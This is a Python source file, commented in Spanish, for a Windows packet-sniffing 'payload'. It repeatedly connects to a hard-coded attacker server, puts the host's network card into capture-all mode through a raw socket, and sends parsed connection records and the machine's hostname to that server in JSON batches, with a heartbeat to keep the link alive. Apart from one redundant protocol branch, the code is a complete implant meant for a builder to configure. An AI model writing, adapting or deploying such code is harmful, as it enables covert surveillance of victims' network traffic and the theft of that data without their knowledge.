#!/usr/bin/env python3
# sniffer_payload_windows.py - Sniffer para Windows

import socket
import struct
import threading
import time
import json
import os
import sys
from datetime import datetime

# ========== CONFIGURACIÓN (se reemplaza al generar) ==========
SERVER_HOST = "192.168.50.146"
SERVER_PORT = 5555
# ============================================================

class SnifferWindows:
    def __init__(self):
        self.running = True
        self.paquetes = []
        self.sock = None
        self.lock = threading.Lock()

    def get_ip_local(self):
        """Obtiene la IP local real"""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            ip = s.getsockname()[0]
            s.close()
            return ip
        except:
            return "127.0.0.1"

    def conectar(self):
        """Conecta al servidor del atacante"""
        while self.running:
            try:
                self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                self.sock.settimeout(5)
                self.sock.connect((SERVER_HOST, SERVER_PORT))
                print("[*] Conectado al servidor")
                return True
            except Exception as e:
                print(f"[!] Error conexión: {e}, reintento en 5s...")
                time.sleep(5)
        return False

    def analizar_paquete(self, data):
        """Analiza el paquete y devuelve información legible"""
        try:
            if len(data) < 20:
                return "Paquete corto"
            
            ip_header = data[:20]
            iph = struct.unpack('!BBHHHBBH4s4s', ip_header)
            
            src_ip = socket.inet_ntoa(iph[8])
            dst_ip = socket.inet_ntoa(iph[9])
            protocol = iph[6]
            
            if protocol == 6:  # TCP
                if len(data) >= 40:
                    tcp_header = data[20:40]
                    src_port, dst_port = struct.unpack('!HH', tcp_header[:4])
                    return f"TCP {src_ip}:{src_port} -> {dst_ip}:{dst_port}"
                return f"TCP {src_ip} -> {dst_ip}"
            elif protocol == 17:  # UDP
                if len(data) >= 28:
                    udp_header = data[20:28]
                    src_port, dst_port = struct.unpack('!HH', udp_header[:4])
                    return f"UDP {src_ip}:{src_port} -> {dst_ip}:{dst_port}"
                return f"UDP {src_ip} -> {dst_ip}"
            elif protocol == 1:  # ICMP
                return f"ICMP {src_ip} -> {dst_ip}"
            elif protocol == 6:
                return f"TCP {src_ip} -> {dst_ip}"
            else:
                return f"IPv4 proto {protocol} {src_ip} -> {dst_ip}"
        except Exception as e:
            return f"Error: {str(e)[:30]}"

    def capturar(self):
        """Captura paquetes usando socket raw"""
        ip_local = self.get_ip_local()
        print(f"[*] IP Local: {ip_local}")
        
        try:
            sniffer = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_IP)
            sniffer.bind((ip_local, 0))
            sniffer.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
            sniffer.ioctl(socket.SIO_RCVALL, socket.RCVALL_ON)
            sniffer.settimeout(1)
            print("[✓] Socket raw creado - Capturando tráfico...")
        except Exception as e:
            print(f"[✗] Error: {e}")
            print("\n🔧 SOLUCIONES:")
            print("  1. Ejecuta como Administrador")
            print("  2. Instala Npcap con modo WinPcap API")
            return False

        while self.running:
            try:
                data, addr = sniffer.recvfrom(65535)
                info = self.analizar_paquete(data)
                
                with self.lock:
                    self.paquetes.append({
                        'timestamp': datetime.now().isoformat(),
                        'data': info
                    })
                    print(f"[+] {info}")
                    
                    if len(self.paquetes) >= 3:
                        self.enviar()
                        
            except socket.timeout:
                continue
            except Exception as e:
                if self.running:
                    print(f"[!] Error: {e}")
                
        try:
            sniffer.ioctl(socket.SIO_RCVALL, socket.RCVALL_OFF)
        except:
            pass
        return True

    def enviar(self):
        """Envía los paquetes capturados al servidor"""
        if not self.paquetes:
            return
        
        with self.lock:
            datos = {
                'tipo': 'sniffer',
                'hostname': socket.gethostname(),
                'sistema': 'windows',
                'timestamp': datetime.now().isoformat(),
                'paquetes': self.paquetes.copy()
            }
            self.paquetes = []
        
        try:
            mensaje = json.dumps(datos).encode('utf-8')
            self.sock.send(mensaje)
            print(f"[→] Enviados {len(datos['paquetes'])} paquetes")
        except Exception as e:
            print(f"[!] Error enviando: {e}")
            self.sock = None

    def heartbeat(self):
        """Mantiene la conexión activa"""
        while self.running:
            time.sleep(20)
            if self.sock:
                try:
                    self.sock.send(b'ping')
                    self.sock.recv(1024)
                except:
                    self.sock = None
                    self.conectar()

    def start(self):
        """Inicia el sniffer"""
        print("=" * 50)
        print("   SNIFFER WINDOWS v2.0")
        print("=" * 50)
        print(f"[*] Servidor: {SERVER_HOST}:{SERVER_PORT}")
        print("-" * 50)
        
        if not self.conectar():
            return
        
        threading.Thread(target=self.heartbeat, daemon=True).start()
        self.capturar()

if __name__ == "__main__":
    sniffer = SnifferWindows()
    sniffer.start()